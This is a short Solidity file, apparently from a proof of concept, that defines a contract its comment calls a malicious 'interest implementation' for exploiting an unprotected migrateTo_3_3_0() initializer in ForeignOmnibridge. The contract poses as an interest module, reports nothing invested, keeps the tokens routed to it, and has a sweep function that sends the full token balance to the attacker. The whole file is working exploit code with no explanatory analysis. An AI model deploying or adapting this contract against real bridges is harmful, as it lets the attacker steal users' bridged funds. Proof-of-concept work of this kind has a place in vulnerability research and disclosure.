pragma solidity 0.7.5;

import "@openzeppelin/contracts/token/ERC20/IERC20.sol";

// Attacker-controlled "interest implementation" for the unprotected
// ForeignOmnibridge.migrateTo_3_3_0() initializer PoC.
contract MaliciousInterestImpl {
    address public immutable attacker;

    constructor(address _attacker) {
        attacker = _attacker;
    }

    function isInterestSupported(address) external pure returns (bool) {
        return true;
    }

    function investedAmount(address) external pure returns (uint256) {
        return 0;
    }

    function invest(address, uint256) external {
        // tokens are already here; keep them
    }

    function withdraw(address, uint256) external {}

    function sweep(address _token) external {
        require(msg.sender == attacker);
        uint256 balance = IERC20(_token).balanceOf(address(this));
        require(IERC20(_token).transfer(attacker, balance));
    }

    function balance(address _token) external view returns (uint256) {
        return IERC20(_token).balanceOf(address(this));
    }
}
